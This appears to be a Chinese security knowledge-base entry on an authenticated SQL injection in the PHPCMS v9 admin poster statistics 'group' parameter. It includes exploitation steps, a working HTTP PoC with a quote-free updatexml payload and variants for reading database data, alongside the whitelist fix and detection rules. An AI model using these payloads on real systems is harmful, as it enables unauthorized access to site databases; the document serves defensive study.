---
id: web-generic-sqli-phpcms-poster-stat-group-orderby-updatexml
title: PHPCMS v9 后台专题统计 SQL 注入：poster stat 的 group 参数被反引号包裹后直拼 GROUP BY，闭合反引号后 ORDER BY 子查询 updatexml 报错
type: scenario
domain: web
path: web/generic/sqli
technique: phpcms-poster-stat-group-orderby-updatexml-sqli
tags:
- php
- phpcms
- cms
- sqli
- group-by
- order-by
- error-based
- updatexml
- admin-panel
- source-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1509
  verified_at: '2026-12-22T06:29:10+08:00'
  notes: 已对照原文正文核对：poster stat 的 group 参数反引号闭合、ORDER BY 子查询 updatexml 无引号报错注入及原文执行语句/修复白名单代码均一致；原图未落盘，未复跑
url: /docs/web/generic/sqli/web-generic-sqli-phpcms-poster-stat-group-orderby-updatexml/
draft: false
kb_aliases:
- PHPCMS poster stat SQL 注入
- poster.php stat group 注入
- PHPCMS GROUP BY 反引号注入
- PHPCMS 后台 updatexml 报错注入
- group 参数 ORDER BY 注入
---

## 一句话结论

PHPCMS v9 后台 `poster/poster.php::stat()` 第 222 行从 `$_GET['group']` 取分组字段并直接拼入 SQL 的 `GROUP BY`（代码只把值用反引号包裹、未做字段白名单），攻击者在 `group` 值里用一个反引号闭合后追加 `ORDER BY (select 1=(updatexml(1,concat(0x5e24,(select user()),0x5e24),1)))`，全程不含单双引号，绕过全局 `addslashes` 对 GET 参数引号的限制，在后台会话下报错注入并回显 `user()` 等信息（末尾 `#` 注释掉原 SQL 余下部分）。

## 原理

- **参数进入标识符位置**：`phpcms/modules/poster/poster.php` 的 `stat()` 第 222 行取 `$group = $_GET['group']`，未限制取值；第 226 行进 `get_one`，再经 `db_mysqli::get_one()` 第 80 行到 `execute()` 执行。SQL 中 `$group` 被反引号包成 `` `$group` `` 放在 `GROUP BY` 后（原文：第 222 行获取变量 `$group` 的值，没有加单引号，加了反引号）。
- **闭合注入**：`group` 传入 `type` + 反引号，闭合模板包的那层反引号，之后的 ` ORDER BY (select 1=(updatexml(...)))#` 成为独立 SQL 片段；`#` 把 ORM 追加的尾部（反引号、`LIMIT` 等）注释掉。原文执行到的语句形如：
  ```sql
  SELECT COUNT(*) AS num FROM `phpcmsv9`.`v9_poster_201707` WHERE `pid`='1' AND `siteid`='1' AND `type`='1' GROUP BY `type` ORDER BY (select 1=(updatexml(1,concat(0x5e24,(select user()),0x5e24),1)))#` LIMIT 1
  ```
- **为什么绕过全局过滤**：PHPCMS 默认全局对 `$_GET`/`$_POST` 做 `addslashes` 转义引号，但本 payload 不出现单/双引号——`updatexml` 的报错标记用十六进制 `0x5e24`（`$`）、取值用 `select user()`，条件用算术等值 `1=(...)`。因此转义层完全不影响。
- **报错回显**：MySQL 的 `updatexml()` 第二个参数要求合法 XPath，`concat(0x5e24, user(), 0x5e24)` 会抛 `XPATH syntax error: '$root@localhost$'`，把查询结果带进错误信息；同样的无引号写法可读 `version()`、`database()` 或经 `concat`/`hex` 读表数据。
- **影响边界**：能报错/布尔读取数据库数据；引号被转义，原文未给出从该点直接 `INTO OUTFILE` 的路径。
- **修复**：第 222/223 行改成先 `in_array($_GET['group'], array('username','area','ip','referer','clicktime','type'))` 白名单校验，再赋默认 `type`，之后才拼接（原文修复代码）。

## 触发条件

- 已登录 PHPCMS v9 后台，拥有 poster（专题/海报）模块统计访问权限；请求需携带有效 `pc_hash`（原文测试环境路径为 `phpcms_v9.6.3_GBK`，未明确声明受影响版本区间）。
- `poster.php::stat()` 中 `group` 参数直接进入 `GROUP BY` 且无白名单。
- MySQL 支持 `updatexml`，且数据库错误回显在页面响应中。

## 利用步骤

1. 登录后台，抓取专题统计请求 `POST/GET /index.php?m=poster&c=poster&a=stat&id=1&click=1&pc_hash=xxxxx`。
2. 将 `group` 参数替换为 `type` + 反引号 + ` ORDER BY (select 1=(updatexml(1,concat(0x5e24,(select user()),0x5e24),1)))#`（URL 编码反引号 `%60`、空格 `%20`、`#` 为 `%23`）。
3. 发送请求，在响应中查看 `XPATH syntax error` 回显（原文截图为 `user()` 结果）。
4. 将 `updatexml` 内的 `user()` 换成 `version()`、`database()` 或 `concat(0x7e,(select ... from ... limit 0,1),0x7e)` 无引号读取数据。
5. 修复：对 `group` 做枚举白名单（只允许 `username|area|ip|referer|clicktime|type`），不匹配时回落到 `type`。

## PoC

```http
GET /index.php?m=poster&c=poster&a=stat&pc_hash=xxxxx&id=1&click=1&group=type%60%20ORDER%20BY%20(select%201=(updatexml(1,concat(0x5e24,(select%20user()),0x5e24),1)))%23 HTTP/1.1
Host: target
Cookie: <admin session>
```

URL 解码后的 `group` 值：

```text
type` ORDER BY (select 1=(updatexml(1,concat(0x5e24,(select user()),0x5e24),1)))#
```

对应 SQL（原文）：

```sql
SELECT COUNT(*) AS num FROM `phpcmsv9`.`v9_poster_201707` WHERE `pid`='1' AND `siteid`='1' AND `type`='1' GROUP BY `type` ORDER BY (select 1=(updatexml(1,concat(0x5e24,(select user()),0x5e24),1)))#` LIMIT 1
```

## 变体与关联

- **同文其它后台注入**：[[web-generic-sqli-phpcms-sitemodel-field-add-info-array-key-insert]]（`insert($_POST['info'])` 数组键闭合列清单）、[[web-generic-sqli-phpcms-message-search-extract-where-array-key-outfile]]（`extract` + `to_sqls` 数组键 INTO OUTFILE）。三者入口和 sink 均不同。
- **ORDER BY / GROUP BY 注入通用手法**：[[web-generic-sqli-filepress-order-orderby-time-blind]]、[[web-generic-sqli-collab-office-printtradeblock-orderby-limit-stacked-hex-blind]]。
- **无引号报错注入写法**：引号被 `addslashes` 拦住时，用十六进制常量（`0x5e24`）、`select user()` 与括号表达式替代字符串字面量；如果 `updatexml` 被禁用可换 `extractvalue` 或时间盲注（`select sleep(3)` 无需引号）。
- **修复代码**：原文修复为
  ```php
  if(in_array($_GET['group'],array('username','area','ip','referer','clicktime','type')))
  {
      $group = " `".$_GET['group']."`";
      $fields = "*, COUNT(".$_GET['group'].") AS num";
      $order = " `num` DESC";
  }
  else
  {
      $group = " `type`";
      $fields = "*, COUNT(type) AS num";
      $order = " `num` DESC";
  }
  ```

## 检测与防御

- **字段白名单**：`GROUP BY`/`ORDER BY` 是标识符位置、无法预处理参数化，唯一可靠做法是按业务枚举白名单取值（如原文修复），禁止直接拼 `$_GET`。
- **错误处理**：生产环境关闭 `display_errors`，不要把数据库错误回显给后台页面；数据库账号最小权限。
- **不能只靠 addslashes**：本 payload 无引号即成立，应结合 WAF 用规则检测 `group`/`order` 类参数中的反引号、`)`、`select`、`updatexml`、`extractvalue`、`sleep`、注释符。
- **检测**：日志中出现 `group=type%60` 或含 `ORDER BY (select` 的后台统计请求；MySQL 错误日志出现 `XPATH syntax error`；poster 统计接口异常高频访问。
